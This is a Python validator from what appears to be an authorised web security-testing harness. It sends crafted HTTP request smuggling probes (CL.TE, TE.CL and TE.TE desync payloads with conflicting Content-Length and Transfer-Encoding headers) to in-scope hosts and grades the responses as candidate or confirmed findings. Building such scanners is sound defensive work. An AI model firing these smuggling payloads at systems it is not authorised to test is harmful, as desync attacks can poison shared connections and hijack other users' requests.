"""
HTTP Request Smuggling Validator

This validator performs active testing for HTTP Request Smuggling vulnerabilities
(CL.TE, TE.CL, TE.TE) by sending crafted requests and analyzing responses.
"""

from __future__ import annotations
import asyncio
import logging
import re
import time
from dataclasses import dataclass, field
from typing import TYPE_CHECKING, Any

import httpx

from .base import Validator, ValidationResult
from .send_failures import SendFailures

if TYPE_CHECKING:
    from harness.models import Finding, HttpExchange

log = logging.getLogger("harness.validators.http_request_smuggling")


@dataclass
class SmugglingTestResult:
    """Result of a request smuggling test."""
    test_type: str  # cl_te, te_cl, te_te
    vulnerable: bool
    severity: str
    detail: str
    evidence: str
    confidence: float = 0.0
    
    def to_dict(self) -> dict:
        return {
            "test_type": self.test_type,
            "vulnerable": self.vulnerable,
            "severity": self.severity,
            "detail": self.detail,
            "evidence": self.evidence,
            "confidence": self.confidence,
        }


def is_unexpected_response(status: int, body: str | None, original_status: int | None) -> bool:
    """Whether a probe's response is unexpected (a potential smuggling anomaly, a
    CANDIDATE only): a status other than the captured exchange's, a 404 (the
    smuggled request's target), a 5xx, or error wording in the body. Pure: the
    leg and the Burp-plane judge use it."""
    # Compare with the original exchange
    if status != original_status:
        return True

    # Check for 404 (our smuggled request target)
    if status == 404:
        return True

    # Check for 500 errors (might indicate smuggling)
    if status >= 500:
        return True

    # Check if response content is different from expected
    # (This is a simple check; in practice, you'd need baseline comparison)
    if body:
        # Look for error messages or unexpected content
        error_patterns = [
            r'error',
            r'exception',
            r'traceback',
            r'internal server error',
            r'500',
            r'404',
        ]
        text_lower = body.lower()
        for pattern in error_patterns:
            if re.search(pattern, text_lower):
                return True

    return False


class HttpRequestSmugglingValidator(Validator):
    """
    Validator for HTTP Request Smuggling vulnerabilities.
    
    Performs active testing by sending crafted requests with conflicting
    Content-Length and Transfer-Encoding headers.
    """
    
    name = "http_request_smuggling_validator"
    finding_classes = {
        "http_request_smuggling",
        "request smuggling",
        "http smuggling",
        "cl.te",
        "te.cl",
        "te.te",
    }
    active = True
    
    def __init__(self, timeout: float = 30.0, max_redirects: int = 0,
                 run_context=None, allowed_hosts: list[str] | None = None):
        self.timeout = timeout
        self.max_redirects = max_redirects
        self.run_context = run_context
        self.allowed_hosts = allowed_hosts or []  # safety item #12: scope lock
        self.user_agent = (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )

    async def __aenter__(self):
        return self

    async def __aexit__(self, *args):
        return None
    
    def get_name(self) -> str:
        return self.name
    
    def get_capability(self) -> str:
        return "http_request_smuggling_detection"
    
    def get_execution_plane(self) -> str:
        return "local_tool"
    
    def plan(self, finding: Finding, exchange: HttpExchange) -> Any:
        """Generate a test plan for HRS validation."""
        from harness.models import TestPlan
        from harness.categories import canonicalize
        import hashlib
        import json

        # Plan ID must incorporate the FULL exchange, not just the URL --
        # see cors_validator.py's plan() for the real, live-reproduced
        # collision this fixes (two different real requests to the same
        # URL producing the same plan_id and clobbering each other).
        exchange_hash = hashlib.sha256(
            json.dumps(exchange.model_dump(), sort_keys=True).encode()
        ).hexdigest()[:16]
        plan_id = f"hrs_{finding.vulnerability_class}_{exchange_hash}"

        return TestPlan(
            id=plan_id,
            capability=self.get_capability(),
            finding_class=finding.vulnerability_class,
            category=canonicalize(finding.vulnerability_class),
            source_exchange_url=exchange.url,
            execution_plane=self.get_execution_plane(),
            # smuggling technique requires a body-bearing method; never replay the captured method verbatim
            rationale=f"HTTP Request Smuggling detection for {exchange.url} (test_types: cl_te, te_cl, te_te)",
            success_signals=["Detect CL.TE, TE.CL, or TE.TE request smuggling vulnerabilities"],
            source_exchange_hash=exchange_hash,
        )
    
    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        """
        Validate an HRS finding by testing for request smuggling vulnerabilities.
        """
        from harness import scope_lock
        if not scope_lock.host_in_scope(exchange.url, self.allowed_hosts):
            return ValidationResult(
                validator=self.name, status="skipped",
                finding_class=finding.vulnerability_class,
                summary=scope_lock.out_of_scope_reason(exchange.url, self.allowed_hosts))
        try:
            base_url = self._get_base_url(exchange.url)
            if not base_url:
                return ValidationResult(
                    validator=self.name,
                    status="error",
                    finding_class=finding.vulnerability_class,
                    confidence=0.0,
                    summary=f"Could not determine base URL from {exchange.url}",
                    evidence="",
                    raw_output="",
                )
            
            from harness import wire_raw
            if wire_raw.real_network(self.run_context):
                return await self._validate_on_the_wire(finding, exchange)

            # Perform HRS tests
            failures = SendFailures()
            tests = await self._perform_hrs_tests(base_url, exchange, failures)
            
            # Check results
            vulnerable_tests = [t for t in tests if t.vulnerable]
            vulnerable = len(vulnerable_tests) > 0
            
            if vulnerable:
                severities = [t.severity for t in vulnerable_tests]
                if "critical" in severities:
                    severity = "critical"
                elif "high" in severities:
                    severity = "high"
                else:
                    severity = "medium"
            else:
                severity = "low"
            
            # The sampler path (the run's client is substituted): a status change /
            # unexpected length / 404 from these probes is NOT a confirmed desync --
            # _send_raw_request uses ordinary httpx and cannot guarantee the claimed
            # CL/TE framing. A match is a CANDIDATE; only the wire path
            # (_validate_on_the_wire) can confirm.
            summary_parts = []
            if vulnerable:
                summary_parts.append(
                    f"HTTP Request Smuggling CANDIDATE (not confirmed): {len(vulnerable_tests)} "
                    f"anomaly type(s) -- ordinary-httpx probe cannot prove raw desync framing")
                for t in vulnerable_tests:
                    summary_parts.append(f"  - {t.test_type.upper()}: {t.detail}")
            else:
                summary_parts.append("No HTTP Request Smuggling anomalies detected")

            if failures.failures and not vulnerable:
                return failures.result(self.name, finding.vulnerability_class, "HTTP smuggling CL_TE/TE_CL/TE_TE")
            return ValidationResult(
                validator=self.name,
                status="not_confirmed",
                finding_class=finding.vulnerability_class,
                confidence=0.4 if vulnerable else 0.1,
                summary=" | ".join(summary_parts),
                evidence=self._build_evidence(tests),
                raw_output=self._build_raw_output(tests),
            )
            
        except Exception as e:  # boundary: error outcome recorded
            log.error(f"HRS validation error: {e}")
            import traceback
            return ValidationResult(
                validator=self.name,
                status="error",
                finding_class=finding.vulnerability_class,
                confidence=0.0,
                summary=f"HRS validation failed: {e}",
                evidence="",
                raw_output=traceback.format_exc(),
            )
    
    # -- the wire path: byte-exact framing (harness/wire_raw.py) -------------

    async def _wire(self, method: str, url: str, headers=(), body: bytes = b"",
                    failures=None, timeout: float | None = None):
        """One byte-exact request on its own connection; the WireResult."""
        from harness import wire_raw
        if failures is not None:
            failures.attempted += 1
        result = await wire_raw.send_raw_h1(
            self.run_context, method, url,
            headers=[("User-Agent", self.user_agent), *headers], body=body,
            capability=self.get_name(), timeout=timeout or min(self.timeout, 10.0))
        outcome = result.outcomes[0] if result.outcomes else None
        if failures is not None and outcome is not None and not outcome.ok:
            failures.outcome(SendFailures.label(method, url), outcome)
        return result

    def _probes(self, url: str, nonce: str) -> list[tuple[str, list, bytes]]:
        """(name, headers, body) of each desync probe. Each smuggles the prefix
        of a request for /<nonce>; on a desynced pair the next request through
        the front end becomes that request's tail, so its answer is the
        answer for /<nonce>."""
        from urllib.parse import urlsplit
        host = urlsplit(url).netloc
        prefix = f"GET /{nonce} HTTP/1.1\r\nX-Ignore: X".encode()
        cl_te = b"0\r\n\r\n" + prefix
        smuggled = (f"GET /{nonce} HTTP/1.1\r\nHost: {host}\r\n"
                    f"Content-Type: application/x-www-form-urlencoded\r\n"
                    f"Content-Length: 10\r\n\r\nx=").encode()
        size_line = f"{len(smuggled):x}\r\n".encode()
        te_cl = size_line + smuggled + b"\r\n0\r\n\r\n"
        form = ("Content-Type", "application/x-www-form-urlencoded")
        return [
            ("cl_te", [form, ("Content-Length", str(len(cl_te))),
                       ("Transfer-Encoding", "chunked")], cl_te),
            ("te_cl", [form, ("Content-Length", str(len(size_line))),
                       ("Transfer-Encoding", "chunked")], te_cl),
            ("te_te", [form, ("Content-Length", str(len(cl_te))),
                       ("Transfer-Encoding", "chunked"), ("Transfer-encoding", "identity")], cl_te),
            ("te_te", [form, ("Content-Length", str(len(cl_te))),
                       ("Transfer-Encoding", " chunked")], cl_te),
        ]

    async def _validate_on_the_wire(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        """Desync probes with the exact framing on the wire.

        A baseline GET of the page, then for each probe: the probe on its own
        connection, a follow-up GET on a NEW connection, and -- when the
        follow-up came back as the smuggled request (its status left the
        baseline's and it answered for /<nonce>: the nonce in its body, or a
        404 where the page answers otherwise) -- a re-baseline GET that must
        answer like the baseline again. That is a confirmed desync: the
        front end and the back end framed the probe differently, and the
        back end joined the probe's leftover bytes to a different client's
        request. A single server that frames the probe either way cannot do
        that (the follow-up shares no connection with the probe). Anything
        weaker -- an unexpected probe answer, a follow-up change that does
        not settle back -- stays a candidate. Stops at the first confirmed
        probe: the pair's shared connection is poisoned after it."""
        import secrets
        url = exchange.url
        failures = SendFailures()
        base = await self._wire("GET", url, failures=failures)
        if base.response is None:
            if failures.failures:
                return failures.result(self.name, finding.vulnerability_class,
                                       "HTTP smuggling baseline")
            return ValidationResult(self.name, "error", finding.vulnerability_class,
                                    summary=f"HTTP smuggling baseline got no answer: {base.error}")
        baseline = base.response.status
        tests: list[SmugglingTestResult] = []
        seen: set[str] = set()
        for name, headers, body in self._probes(url, "hrs" + secrets.token_hex(6)):
            nonce = body.split(b"GET /", 1)[1].split(b" ", 1)[0].decode()
            probe = await self._wire("POST", url, headers, body, failures=failures)
            if not probe.executed:
                tests.append(SmugglingTestResult(name, False, "low",
                                                 f"{name.upper()} probe not sent: {probe.error}", "", 0.0))
                continue
            follow = await self._wire("GET", url, failures=failures)
            f = follow.response
            hit = (f is not None and f.status != baseline
                   and (nonce in f.text or (f.status == 404 and baseline != 404)))
            if hit:
                again = await self._wire("GET", url, failures=failures)
                settled = again.response is not None and again.response.status == baseline
                evidence = (f"baseline GET {baseline}; {name.upper()} probe sent byte-exact "
                            f"({len(probe.sent)} bytes, CL and TE as written); follow-up GET on a "
                            f"new connection answered {f.status} for the smuggled /{nonce}"
                            f"{' (nonce in body)' if nonce in f.text else ''}; re-baseline "
                            f"{again.response.status if again.response else 'unanswered'}")
                if settled:
                    tests.append(SmugglingTestResult(
                        name, True, "critical",
                        f"{name.upper()} desync confirmed: a different connection's request was "
                        f"answered as the smuggled one", evidence, 0.95))
                    break
                tests.append(SmugglingTestResult(
                    name, True, "high", f"{name.upper()} follow-up changed but did not settle back",
                    evidence, 0.6))
            elif probe.response is None or probe.response.status >= 500:
                # A probe the back end hangs on (it waits for bytes the front end
                # never forwarded) or fails on: the timing/error signal of a desync.
                what = (f"answered {probe.response.status}" if probe.response is not None
                        else f"got no answer ({probe.error})")
                tests.append(SmugglingTestResult(
                    name, True, "medium", f"{name.upper()} probe {what}",
                    f"baseline {baseline}; probe {what}", 0.5))
            elif name not in seen:
                tests.append(SmugglingTestResult(name, False, "low",
                                                 f"No {name.upper()} desync detected", "", 0.1))
            seen.add(name)

        confirmed = [t for t in tests if t.vulnerable and t.confidence >= 0.95]
        leads = [t for t in tests if t.vulnerable and t not in confirmed]
        raw = self._build_raw_output(tests)
        if confirmed:
            t = confirmed[0]
            return ValidationResult(
                self.name, "confirmed", finding.vulnerability_class, confidence=0.95,
                summary=f"HTTP Request Smuggling confirmed ({t.test_type.upper()}): {t.detail}",
                evidence=t.evidence, raw_output=raw)
        if failures.failures and not leads:
            return failures.result(self.name, finding.vulnerability_class,
                                   "HTTP smuggling CL_TE/TE_CL/TE_TE")
        if leads:
            return ValidationResult(
                self.name, "not_confirmed", finding.vulnerability_class, confidence=0.4,
                summary="HTTP Request Smuggling CANDIDATE (not confirmed): "
                        + " | ".join(f"{t.test_type.upper()}: {t.detail}" for t in leads),
                limitation="The framing went out byte-exact, but no follow-up on another "
                           "connection was answered as the smuggled request and settled back.",
                evidence=self._build_evidence(tests), raw_output=raw)
        return ValidationResult(
            self.name, "not_confirmed", finding.vulnerability_class, confidence=0.1,
            summary="No HTTP Request Smuggling anomalies detected (framing sent byte-exact)",
            evidence=self._build_evidence(tests), raw_output=raw)

    def _get_base_url(self, url: str) -> str:
        """Extract base URL from a full URL."""
        from urllib.parse import urlparse
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"
    
    async def _perform_hrs_tests(self, base_url: str, exchange: HttpExchange, failures=None) -> list[SmugglingTestResult]:
        """Perform all HRS test types."""
        tests = []
        
        # Test CL.TE
        tests.append(await self._test_cl_te(base_url, exchange, failures))
        
        # Test TE.CL
        tests.append(await self._test_te_cl(base_url, exchange, failures))
        
        # Test TE.TE
        tests.append(await self._test_te_te(base_url, exchange, failures))
        
        return tests
    
    async def _test_cl_te(self, base_url: str, exchange: HttpExchange, failures=None) -> SmugglingTestResult:
        """
        Test for CL.TE vulnerability.
        
        Front-end uses Content-Length, back-end uses Transfer-Encoding.
        """
        # Build CL.TE payload
        # POST with both Content-Length and Transfer-Encoding
        # Body: "0\r\n\r\nGET /404 HTTP/1.1\r\nHost: example.com\r\n\r\n"
        
        smuggled_request = "GET /404 HTTP/1.1\r\nHost: " + base_url.split('//')[1] + "\r\n\r\n"
        body = "0\r\n\r\n" + smuggled_request
        
        # Content-Length is the length of "0\r\n\r\n" (6 bytes)
        headers = {
            "Content-Length": "6",
            "Transfer-Encoding": "chunked",
            "User-Agent": self.user_agent,
            "Connection": "keep-alive",
        }
        
        try:
            # Send the smuggled request
            response1 = await self._send_raw_request(
                "POST",  # smuggling technique requires a body-bearing method; never replay the captured method
                exchange.url,
                failures=failures,
                headers=headers,
                body=body,
            )
            
            if response1 is None:
                return SmugglingTestResult(
                    test_type="cl_te",
                    vulnerable=False,
                    severity="low",
                    detail="Could not send CL.TE test request",
                    evidence="",
                    confidence=0.0,
                )
            
            # Send a follow-up request on the same connection
            # If vulnerable, this might return the smuggled request's response
            followup_headers = {
                "User-Agent": self.user_agent,
                "Connection": "keep-alive",
            }
            
            # Wait a moment for the smuggled request to be processed
            await asyncio.sleep(0.5)
            
            response2 = await self._send_raw_request(
                "GET",
                exchange.url,
                failures=failures,
                headers=followup_headers,
                body="",
            )
            
            # Check if the follow-up request returned the smuggled response
            if response2 and response2.status_code == 404:
                return SmugglingTestResult(
                    test_type="cl_te",
                    vulnerable=True,
                    severity="critical",
                    detail="CL.TE vulnerability confirmed - smuggled request was processed",
                    evidence=f"Smuggled GET /404 returned 404 in follow-up request",
                    confidence=0.95,
                )
            
            # Alternative detection: check if response contains unexpected content
            if response1 and self._is_unexpected_response(response1, exchange):
                return SmugglingTestResult(
                    test_type="cl_te",
                    vulnerable=True,
                    severity="critical",
                    detail="CL.TE vulnerability suspected - unexpected response received",
                    evidence=f"Response status: {response1.status_code}, content length: {len(response1.text)}",
                    confidence=0.85,
                )
            
            return SmugglingTestResult(
                test_type="cl_te",
                vulnerable=False,
                severity="low",
                detail="No CL.TE vulnerability detected",
                evidence="",
                confidence=0.1,
            )
            
        except Exception as e:  # boundary: the error makes the verdict incomplete, never "no anomaly"
            log.debug(f"CL.TE test error: {e}")
            if failures is not None:
                failures.exception("CL.TE test", e)
            return SmugglingTestResult(
                test_type="cl_te",
                vulnerable=False,
                severity="low",
                detail=f"CL.TE test failed: {e}",
                evidence="",
                confidence=0.0,
            )
    
    async def _test_te_cl(self, base_url: str, exchange: HttpExchange, failures=None) -> SmugglingTestResult:
        """
        Test for TE.CL vulnerability.
        
        Front-end uses Transfer-Encoding, back-end uses Content-Length.
        """
        # Build TE.CL payload
        # POST with both Content-Length and Transfer-Encoding: chunked
        # Body: chunked encoding with Content-Length that doesn't match
        
        smuggled_request = "GET /404 HTTP/1.1\r\nHost: " + base_url.split('//')[1] + "\r\n\r\n"
        
        # We'll send: chunk size (hex) + data + chunk size 0
        # Content-Length should be smaller than the actual chunked body
        chunk_data = smuggled_request
        chunk_size = len(chunk_data)
        chunk_size_hex = format(chunk_size, 'x')
        
        # Body: chunk_size_hex\r\nchunk_data\r\n0\r\n\r\n
        body = f"{chunk_size_hex}\r\n{chunk_data}\r\n0\r\n\r\n"
        
        # Set Content-Length to be smaller than actual body
        # This should cause back-end to process only part of the body
        content_length = len(f"{chunk_size_hex}\r\n") + 4  # Just the chunk header + 4 bytes
        
        headers = {
            "Content-Length": str(content_length),
            "Transfer-Encoding": "chunked",
            "User-Agent": self.user_agent,
            "Connection": "keep-alive",
        }
        
        try:
            # Send the TE.CL test request
            response1 = await self._send_raw_request(
                "POST",  # smuggling technique requires a body-bearing method; never replay the captured method
                exchange.url,
                failures=failures,
                headers=headers,
                body=body,
            )
            
            if response1 is None:
                return SmugglingTestResult(
                    test_type="te_cl",
                    vulnerable=False,
                    severity="low",
                    detail="Could not send TE.CL test request",
                    evidence="",
                    confidence=0.0,
                )
            
            # Send follow-up request
            await asyncio.sleep(0.5)
            
            followup_headers = {
                "User-Agent": self.user_agent,
                "Connection": "keep-alive",
            }
            
            response2 = await self._send_raw_request(
                "GET",
                exchange.url,
                failures=failures,
                headers=followup_headers,
                body="",
            )
            
            # Check if smuggled request was processed
            if response2 and response2.status_code == 404:
                return SmugglingTestResult(
                    test_type="te_cl",
                    vulnerable=True,
                    severity="critical",
                    detail="TE.CL vulnerability confirmed - smuggled request was processed",
                    evidence=f"Smuggled GET /404 returned 404 in follow-up request",
                    confidence=0.95,
                )
            
            if response1 and self._is_unexpected_response(response1, exchange):
                return SmugglingTestResult(
                    test_type="te_cl",
                    vulnerable=True,
                    severity="critical",
                    detail="TE.CL vulnerability suspected - unexpected response received",
                    evidence=f"Response status: {response1.status_code}",
                    confidence=0.85,
                )
            
            return SmugglingTestResult(
                test_type="te_cl",
                vulnerable=False,
                severity="low",
                detail="No TE.CL vulnerability detected",
                evidence="",
                confidence=0.1,
            )
            
        except Exception as e:  # boundary: the error makes the verdict incomplete, never "no anomaly"
            log.debug(f"TE.CL test error: {e}")
            if failures is not None:
                failures.exception("TE.CL test", e)
            return SmugglingTestResult(
                test_type="te_cl",
                vulnerable=False,
                severity="low",
                detail=f"TE.CL test failed: {e}",
                evidence="",
                confidence=0.0,
            )
    
    async def _test_te_te(self, base_url: str, exchange: HttpExchange, failures=None) -> SmugglingTestResult:
        """
        Test for TE.TE vulnerability.
        
        Both servers use Transfer-Encoding but handle it differently.
        """
        # Build TE.TE payload with multiple Transfer-Encoding headers
        smuggled_request = "GET /404 HTTP/1.1\r\nHost: " + base_url.split('//')[1] + "\r\n\r\n"
        
        # Body: chunked with obfuscated Transfer-Encoding
        body = "0\r\n\r\n" + smuggled_request
        
        # Multiple Transfer-Encoding headers
        headers = {
            "Transfer-Encoding": "chunked",
            "X-Transfer-Encoding": "identity",  # Obfuscation attempt
            "User-Agent": self.user_agent,
            "Connection": "keep-alive",
        }
        
        try:
            # Try with standard TE.TE
            response1 = await self._send_raw_request(
                "POST",  # smuggling technique requires a body-bearing method; never replay the captured method
                exchange.url,
                failures=failures,
                headers=headers,
                body=body,
            )
            
            if response1 and response1.status_code == 404:
                return SmugglingTestResult(
                    test_type="te_te",
                    vulnerable=True,
                    severity="high",
                    detail="TE.TE vulnerability confirmed with obfuscated headers",
                    evidence=f"Smuggled GET /404 returned 404",
                    confidence=0.90,
                )
            
            # Try with different obfuscation
            headers2 = {
                "Transfer-Encoding": "chunked, identity",
                "User-Agent": self.user_agent,
                "Connection": "keep-alive",
            }
            
            response2 = await self._send_raw_request(
                "POST",  # smuggling technique requires a body-bearing method; never replay the captured method
                exchange.url,
                failures=failures,
                headers=headers2,
                body=body,
            )
            
            if response2 and response2.status_code == 404:
                return SmugglingTestResult(
                    test_type="te_te",
                    vulnerable=True,
                    severity="high",
                    detail="TE.TE vulnerability confirmed with comma-separated headers",
                    evidence=f"Smuggled GET /404 returned 404",
                    confidence=0.90,
                )
            
            if (response1 or response2) and self._is_unexpected_response(response1 or response2, exchange):
                return SmugglingTestResult(
                    test_type="te_te",
                    vulnerable=True,
                    severity="high",
                    detail="TE.TE vulnerability suspected - unexpected response",
                    evidence=f"Response status: {(response1 or response2).status_code}",
                    confidence=0.75,
                )
            
            return SmugglingTestResult(
                test_type="te_te",
                vulnerable=False,
                severity="low",
                detail="No TE.TE vulnerability detected",
                evidence="",
                confidence=0.1,
            )
            
        except Exception as e:  # boundary: the error makes the verdict incomplete, never "no anomaly"
            log.debug(f"TE.TE test error: {e}")
            if failures is not None:
                failures.exception("TE.TE test", e)
            return SmugglingTestResult(
                test_type="te_te",
                vulnerable=False,
                severity="low",
                detail=f"TE.TE test failed: {e}",
                evidence="",
                confidence=0.0,
            )
    
    async def _send_raw_request(
        self,
        method: str,
        url: str,
        headers: dict = None,
        body: str = "",
        failures=None,
    ) -> httpx.Response | None:
        """Send a raw HTTP request with custom headers and body."""
        if failures is not None:
            failures.attempted += 1
        headers = headers or {}
        headers['User-Agent'] = self.user_agent
        
        try:
            from harness.run_context import TypedRequest
            # Only through the run (Validator's no-run guard).
            # The probe writes CL/TE/Connection on purpose; the
            # transport drops them for every caller that has not opted in.
            outcome = await self.run_context.executor().execute(
                TypedRequest(method, url, headers=headers, body=body or None),
                capability=self.get_name(), max_redirects=self.max_redirects,
                allow_framing_headers=True)
            if not outcome.ok:
                if failures is not None:
                    failures.outcome(SendFailures.label(method, url), outcome)
                return None
            return outcome.to_httpx_response(method, url)
        except Exception as e:  # boundary: logged at debug
            if failures is not None:
                failures.exception(SendFailures.label(method, url), e)
            log.debug(f"Request to {url} failed: {e}")
            return None
    
    def _is_unexpected_response(self, response: httpx.Response, exchange: HttpExchange) -> bool:
        """Check if a response is unexpected (indicating potential smuggling)."""
        return is_unexpected_response(response.status_code, response.text, exchange.response_status)

    def _build_evidence(self, tests: list[SmugglingTestResult]) -> str:
        """Build evidence string from test results."""
        vulnerable = [t for t in tests if t.vulnerable]
        if not vulnerable:
            return "No HTTP Request Smuggling vulnerabilities detected"
        
        parts = []
        for t in vulnerable:
            parts.append(f"{t.test_type.upper()}: {t.detail} ({t.severity})")
        return " | ".join(parts)
    
    def _build_raw_output(self, tests: list[SmugglingTestResult]) -> str:
        """Build raw output from test results."""
        import json
        return json.dumps([t.to_dict() for t in tests], indent=2)
